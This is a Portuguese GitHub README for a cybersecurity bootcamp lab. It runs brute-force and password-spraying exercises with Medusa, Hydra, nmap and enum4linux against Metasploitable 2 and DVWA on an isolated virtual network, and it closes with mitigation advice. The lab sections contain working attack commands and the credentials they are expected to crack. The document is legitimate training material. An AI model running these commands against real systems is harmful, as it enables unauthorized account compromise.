# Desafio DIO — Simulação de Ataques de Força Bruta com Kali Linux e Medusa

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Cybersecurity](https://img.shields.io/badge/Cybersecurity-FF0000?style=for-the-badge&logo=hackaday&logoColor=white)

## Índice

- [Sobre o Projeto](#-sobre-o-projeto)
- [Objetivos de Aprendizagem](#-objetivos-de-aprendizagem)
- [Ambiente de Laboratório](#-ambiente-de-laboratório)
- [Cenários de Ataque](#-cenários-de-ataque)
  - [Cenário 1 — Força Bruta em FTP](#cenário-1--força-bruta-em-ftp)
  - [Cenário 2 — Força Bruta em Formulário Web (DVWA)](#cenário-2--força-bruta-em-formulário-web-dvwa)
  - [Cenário 3 — Password Spraying em SMB](#cenário-3--password-spraying-em-smb)
- [Medidas de Mitigação](#-medidas-de-mitigação)
- [Estrutura do Repositório](#-estrutura-do-repositório)
- [Reflexões e Aprendizados](#-reflexões-e-aprendizados)
- [Referências](#-referências)
- [Disclaimer](#%EF%B8%8F-disclaimer)

---

## Sobre o Projeto

Construir uma base técnica e reflexiva sobre testes de intrusão (*penetration testing*), relacionando as práticas de laboratório à manutenção segura de aplicações SaaS.
## 1. Por que estudar pentest na manutenção de um SaaS?

Um SaaS não é apenas uma aplicação web. É um conjunto de componentes que formam uma superfície de ataque:

- interfaces web e móveis;
- APIs públicas e privadas;
- autenticação, autorização e gestão de sessões;
- serviços internos, filas e comunicação entre microsserviços;
- bancos de dados, caches e armazenamento de objetos;
- infraestrutura de nuvem, DNS, certificados, proxies e contêineres;
- pipelines de CI/CD, dependências e segredos;
- integrações externas e processos operacionais.

A segurança precisa acompanhar todo o ciclo de vida do produto. Uma funcionalidade nova pode introduzir uma falha de autorização; uma alteração no proxy pode expor uma porta; uma dependência atualizada pode trazer uma vulnerabilidade; uma configuração de observabilidade pode registrar dados pessoais em excesso.

O pentest ajuda a avaliar o sistema pela perspectiva de quem tenta ultrapassar suas barreiras. Ele complementa, mas não substitui:

- revisão de código;
- análise estática (SAST) e dinâmica (DAST);
- análise de dependências e imagens de contêineres;
- gestão de vulnerabilidades e correções;
- threat modeling;
- revisão de arquitetura e configuração;
- monitoramento, resposta a incidentes e testes de recuperação.

**Reflexão:** segurança não é um selo obtido uma única vez. É uma propriedade continuamente verificada. O teste de intrusão fornece evidências sobre um recorte do sistema, em um momento específico, sob determinadas condições.

## 2. Conceitos fundamentais

### 2.1 Pentest, vulnerability assessment e hardening

| Prática | Pergunta principal | Resultado esperado |
|---|---|---|
| Vulnerability assessment | Quais vulnerabilidades ou configurações frágeis são detectáveis? | Inventário priorizado de possíveis problemas |
| Pentest | É possível explorar uma fraqueza dentro do escopo autorizado e qual seria seu impacto? | Evidências reproduzíveis, impacto e recomendações |
| Hardening | Como reduzir a superfície de ataque e fortalecer a configuração? | Configurações e controles mais resistentes |
| Security monitoring | Estamos detectando comportamentos suspeitos e falhas? | Alertas, trilhas de auditoria e capacidade de resposta |

Um scanner pode apontar uma versão potencialmente vulnerável, mas isso não prova, por si só, que a aplicação esteja explorável. O pentest exige validação cuidadosa, análise de contexto e evidência.

### 2.2 Superfície de ataque

É o conjunto de pontos pelos quais um agente poderia interagir com o sistema. Em um SaaS, exemplos incluem:

- endpoints HTTP e GraphQL;
- portas de administração;
- serviços de SSH e bancos de dados;
- formulários de login, recuperação de senha e upload;
- endpoints de webhook;
- buckets e objetos com permissões inadequadas;
- painéis de observabilidade;
- credenciais, tokens e chaves expostos em logs ou repositórios.

A pergunta operacional não é apenas “o servidor está protegido?”, mas também: **quais componentes estão acessíveis, por quem, com quais permissões e sob quais condições?**

### 2.3 Princípios que orientam os testes

1. **Menor privilégio:** cada usuário, serviço e processo deve ter somente as permissões necessárias.
2. **Defesa em profundidade:** não depender de um único controle.
3. **Secure by default:** configurações iniciais devem ser seguras.
4. **Zero Trust:** validar identidade, contexto e autorização em cada fronteira relevante.
5. **Separação de ambientes:** desenvolvimento, homologação e produção não devem compartilhar segredos ou dados desnecessariamente.
6. **Minimização de dados:** coletar e reter apenas o necessário, com proteção adequada.
7. **Fail securely:** falhas não devem liberar acesso nem revelar detalhes internos.
8. **Rastreabilidade:** ações relevantes devem gerar eventos de auditoria protegidos contra alteração indevida.


---

## Objetivos de Aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB)
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado
- Documentar processos técnicos de forma clara e estruturada
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação
- Utilizar o GitHub como portfólio técnico

---

## Ambiente de Laboratório

### Topologia da Rede

```
┌─────────────────────┐         ┌─────────────────────────┐
│    KALI LINUX        │         │   METASPLOITABLE 2       │
│    (Atacante)        │◄───────►│   (Alvo)                 │
│                      │         │                          │
│  IP: 192.168.56.101  │  Rede   │  IP: 192.168.56.102      │
│  RAM: 2 GB           │ Host-   │  RAM: 1 GB               │
│  Medusa instalado    │  Only   │  FTP, SSH, SMB, HTTP      │
│                      │         │  DVWA configurado         │
└─────────────────────┘         └─────────────────────────┘
```

### Requisitos

| Componente | Versão / Especificação |
|---|---|
| **Hypervisor** | VirtualBox 7.x |
| **VM Atacante** | Kali Linux 2024.x+ |
| **VM Alvo** | Metasploitable 2 |
| **Rede** | Host-Only Adapter (vboxnet0) |
| **Faixa de IP** | 192.168.56.0/24 |

### Passo a Passo — Configuração do Ambiente

**[docs/01-configuracao-ambiente.md](docs/01-configuracao-ambiente.md)**

**Resumo:**

1. **Instalar o VirtualBox** e criar o adaptador Host-Only
2. **Importar/Instalar o Kali Linux** — configurar placa de rede como Host-Only
3. **Importar o Metasploitable 2** — configurar placa de rede como Host-Only
4. **Configurar IPs estáticos** nas duas máquinas
5. **Validar conectividade** entre as VMs com `ping`

```bash
# No Kali Linux — testar conectividade com o alvo
ping -c 4 192.168.56.102

# No Metasploitable 2 — testar conectividade com o atacante
ping -c 4 192.168.56.101
```

---

## Cenários de Ataque

### Cenário 1 — Força Bruta em FTP

**Objetivo:** Realizar um ataque de força bruta contra o serviço FTP do Metasploitable 2 utilizando o Medusa.

**Ferramenta:** Medusa  
**Serviço alvo:** vsftpd (porta 21)  
[docs/02-ataque-ftp.md](docs/02-ataque-ftp.md)

#### Reconhecimento

```bash
# Verificar se o serviço FTP está ativo
nmap -sV -p 21 192.168.56.102
```

**Saída esperada:**
```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```

#### Execução do Ataque

```bash
# Ataque de força bruta com Medusa contra o FTP
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f -v 4
```

| Parâmetro | Descrição |
|---|---|
| `-h` | Host alvo |
| `-U` | Arquivo com lista de usuários |
| `-P` | Arquivo com lista de senhas |
| `-M` | Módulo do serviço (ftp) |
| `-t` | Número de threads simultâneas |
| `-f` | Parar ao encontrar a primeira credencial válida |
| `-v 4` | Nível de verbosidade (máximo) |

#### Resultado Esperado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

#### Validação do Acesso

```bash
# Confirmar o acesso com as credenciais encontradas
ftp 192.168.56.102
# Login: msfadmin
# Senha: msfadmin
```

---

### Cenário 2 — Força Bruta em Formulário Web (DVWA)

**Objetivo:** Automatizar tentativas de login no formulário web do DVWA via Medusa (módulo HTTP).

**Ferramenta:** Medusa (módulo `http`)  
**Serviço alvo:** DVWA (Damn Vulnerable Web Application) — porta 80  
[docs/03-ataque-dvwa.md](docs/03-ataque-dvwa.md)

#### Preparação do DVWA

1. Acessar o DVWA no navegador: `http://192.168.56.102/dvwa`
2. Login padrão: `admin` / `password`
3. Configurar o nível de segurança para **Low** em "DVWA Security"
4. Navegar até a seção **"Brute Force"**

#### Execução com Medusa (HTTP)

```bash
# Ataque de força bruta contra autenticação HTTP Basic do DVWA
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M http -m DIR:/dvwa -t 4 -f -v 4
```

#### Abordagem Alternativa com Hydra

Como o DVWA usa formulário HTTP POST, o **Hydra** é uma alternativa mais adequada para formulários web:

```bash
# Usando Hydra para formulário HTTP POST do DVWA
hydra -l admin -P wordlists/senhas.txt 192.168.56.102 http-get-form \
  "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=<seu_cookie>; security=low"
```

> **Nota:** O Medusa suporta HTTP Basic Auth nativamente. Para formulários POST complexos como o DVWA, o Hydra oferece maior flexibilidade com o módulo `http-post-form`.

#### Resultado Esperado

```
[80][http-get-form] host: 192.168.56.102   login: admin   password: password
```

---

### Cenário 3 — Password Spraying em SMB

**Objetivo:** Realizar password spraying contra o serviço SMB do Metasploitable 2, combinando enumeração de usuários com tentativas de autenticação.

**Ferramenta:** Medusa + enum4linux  
**Serviço alvo:** Samba/SMB (portas 139/445)  
[docs/04-ataque-smb.md](docs/04-ataque-smb.md)

#### Enumeração de Usuários

```bash
# Enumerar usuários do sistema via SMB
enum4linux -U 192.168.56.102
```

**Saída esperada (parcial):**
```
user:[msfadmin] rid:[0x3e8]
user:[user] rid:[0x3ea]
user:[service] rid:[0x3ec]
user:[postgres] rid:[0x3f0]
```

#### Preparação da Wordlist de Spray

No password spraying, usamos **poucas senhas** contra **muitos usuários**:

```bash
# Criar lista de senhas comuns para spray
cat wordlists/senhas-spray.txt
# 123456
# password
# admin
# msfadmin
```

#### Execução do Ataque

```bash
# Password spraying em SMB com Medusa
medusa -h 192.168.56.102 -U wordlists/usuarios-smb.txt -P wordlists/senhas-spray.txt -M smbnt -t 2 -v 4
```

| Parâmetro | Descrição |
|---|---|
| `-M smbnt` | Módulo SMB (NT LM Authentication) |
| `-t 2` | Poucas threads (simula spray lento) |

#### Resultado Esperado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

#### Validação

```bash
# Validar acesso SMB com as credenciais encontradas
smbclient -L //192.168.56.102 -U msfadmin%msfadmin
```

---

## Medidas de Mitigação

Após executar os ataques, é fundamental compreender como **prevenir** essas vulnerabilidades:

### 1. Políticas de Senha Forte

| Requisito | Recomendação |
|---|---|
| Comprimento mínimo | 12+ caracteres |
| Complexidade | Maiúsculas, minúsculas, números, símbolos |
| Histórico | Impedir reutilização das últimas 10 senhas |
| Expiração | Rotação a cada 90 dias (ou uso de passkeys) |

### 2. Proteção contra Força Bruta

```bash
# Exemplo: Configurar Fail2Ban para proteger o FTP
sudo apt install fail2ban

# Criar configuração para vsftpd
sudo cat > /etc/fail2ban/jail.d/vsftpd.conf << EOF
[vsftpd]
enabled  = true
port     = ftp,ftp-data,ftps,ftps-data
filter   = vsftpd
logpath  = /var/log/vsftpd.log
maxretry = 3
bantime  = 3600
findtime = 600
EOF

sudo systemctl restart fail2ban
```

### 3. Outras Medidas Essenciais

| Medida | Descrição |
|---|---|
| **MFA (Autenticação Multifator)** | Adicionar segundo fator de autenticação |
| **Rate Limiting** | Limitar tentativas de login por IP/tempo |
| **Monitoramento de Logs** | Alertas para tentativas de login excessivas |
| **Segmentação de Rede** | Isolar serviços críticos em VLANs separadas |
| **Desativar serviços desnecessários** | Remover FTP se não utilizado; preferir SFTP |
| **CAPTCHA** | Adicionar desafios em formulários web |
| **Account Lockout** | Bloquear conta após N tentativas falhas |
| **IDS/IPS** | Implementar Snort, Suricata ou equivalente |

### 4. Hardening de Serviços

```bash
# Desabilitar FTP anônimo no vsftpd
echo "anonymous_enable=NO" >> /etc/vsftpd.conf

# Restringir acesso SMB por IP
echo "hosts allow = 192.168.1.0/24" >> /etc/samba/smb.conf

# Configurar SSH para usar apenas chaves
echo "PasswordAuthentication no" >> /etc/ssh/sshd_config
```

---

## 📁 Estrutura do Repositório

```
📦 desafio-dio-cybersecurity/
├── 📄 README.md                          # Este arquivo
├── 📂 docs/
│   ├── 01-configuracao-ambiente.md       # Guia de configuração das VMs
│   ├── 02-ataque-ftp.md                  # Documentação detalhada - FTP
│   ├── 03-ataque-dvwa.md                 # Documentação detalhada - DVWA
│   └── 04-ataque-smb.md                  # Documentação detalhada - SMB
├── 📂 wordlists/
│   ├── usuarios.txt                      # Lista de usuários para FTP/Web
│   ├── senhas.txt                        # Lista de senhas comuns
│   ├── usuarios-smb.txt                  # Usuários enumerados via SMB
│   └── senhas-spray.txt                  # Senhas para password spraying
└── README.md                         # Instruções para adicionar prints

```

---

## Reflexões e Aprendizados

### O que aprendi com este desafio:

1. **Força bruta é simples, mas eficaz contra senhas fracas** — Ferramentas como Medusa automatizam milhares de tentativas em segundos. Senhas como `admin`, `123456` ou `password` são quebradas instantaneamente.

2. **A defesa em camadas é essencial** — Não basta ter uma senha forte. É preciso combinar MFA, rate limiting, monitoramento e segmentação de rede para uma proteção robusta.

3. **Enumerar é metade do ataque** — Antes de atacar, o reconhecimento (nmap, enum4linux) fornece informações cruciais sobre serviços e usuários. Reduzir a superfície de ataque é a primeira linha de defesa.

4. **Cada serviço exige abordagem diferente** — FTP usa autenticação simples, DVWA usa formulários HTTP com cookies, e SMB usa NTLM. Entender o protocolo é fundamental para o ataque e para a defesa.

5. **Ambientes vulneráveis são ótimos para aprender** — O Metasploitable 2 e o DVWA proporcionam um playground seguro para praticar sem riscos legais ou éticos.

### Conceitos-chave consolidados:

- **Brute Force:** Tentativa exaustiva de todas as combinações possíveis
- **Dictionary Attack:** Ataque usando listas de palavras prováveis (wordlists)
- **Password Spraying:** Poucas senhas testadas contra muitos usuários
- **Credential Stuffing:** Uso de credenciais vazadas de outros serviços

---

## Referências

- [Kali Linux — Documentação Oficial](https://www.kali.org/docs/)
- [Medusa — Repositório GitHub](https://github.com/jmk-foofus/medusa)
- [Metasploitable 2 — Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [OWASP — Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)
- [Fail2Ban — Documentação](https://www.fail2ban.org/)
- [NIST SP 800-63B — Digital Identity Guidelines](https://pages.nist.gov/800-63-3/sp800-63b.html)

---